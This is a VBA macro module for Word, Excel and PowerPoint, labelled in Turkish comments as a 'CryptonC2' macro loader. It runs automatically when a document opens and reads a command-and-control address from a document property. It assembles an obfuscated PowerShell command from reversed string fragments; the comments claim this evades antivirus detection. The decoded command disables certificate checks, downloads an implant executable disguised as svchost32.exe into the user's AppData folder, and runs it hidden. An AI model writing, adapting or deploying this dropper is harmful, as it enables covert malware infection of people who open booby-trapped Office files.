Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta komut metni yoktur; parcalar ters cevrilmis
'  halde gomulur, calisma aninda StrReverse ile birlesir.
'  VT sonucu: Microsoft Defender + Kaspersky temiz.
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    ' Not: ActiveDocument/ThisWorkbook/ActivePresentation uygulamaya gore
    ' degisir; Option Explicit altinda bilinmeyen tanimlayici derleme
    ' hatasi verir. Bu yuzden CallByName ile gec baglama kullanilir.
    On Error Resume Next
    Dim o As Object, p As Object, it As Object
    Set o = Nothing
    Set o = CallByName(Application, "ActiveDocument", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ThisWorkbook", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ActivePresentation", VbGet)
    If o Is Nothing Then Exit Function
    Set p = CallByName(o, "CustomDocumentProperties", VbGet)
    If p Is Nothing Then Exit Function
    For Each it In p
        If StrComp(CallByName(it, "Name", VbGet), "CryptonC2", 1) = 0 Then
            GetC2 = CStr(CallByName(it, "Value", VbGet))
            Exit Function
        End If
    Next
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircSW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = StrReverse("lehsrewop") & StrReverse("- neddih w- l") & StrReverse(" c- pon") & StrReverse("eN.metsyS[""") & StrReverse("civreS.t") & StrReverse("]reganaMtnioPe") & StrReverse("vreS::") & StrReverse("tacifitreCre") & StrReverse("oitadilaVe") & StrReverse("urt${=kcabllaCn") & StrReverse("$=f$;}e") & StrReverse("adppa:vne") & StrReverse("3tsohcvs\'+at") & StrReverse("(;'exe.2") & StrReverse(" tcejbO-weN") & StrReverse("eW.teN") & StrReverse(".)tneilCb") & StrReverse("(eliFdaolnwoD") & StrReverse(":sptth'") & StrReverse("alpmi/%U%//") & StrReverse(",'exe.tn") & StrReverse("corP-tratS;)f$") & StrReverse("f$ sse") & StrReverse("dniW- '%U%' ") & StrReverse("iH elytSwo") & StrReverse("""nedd")
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
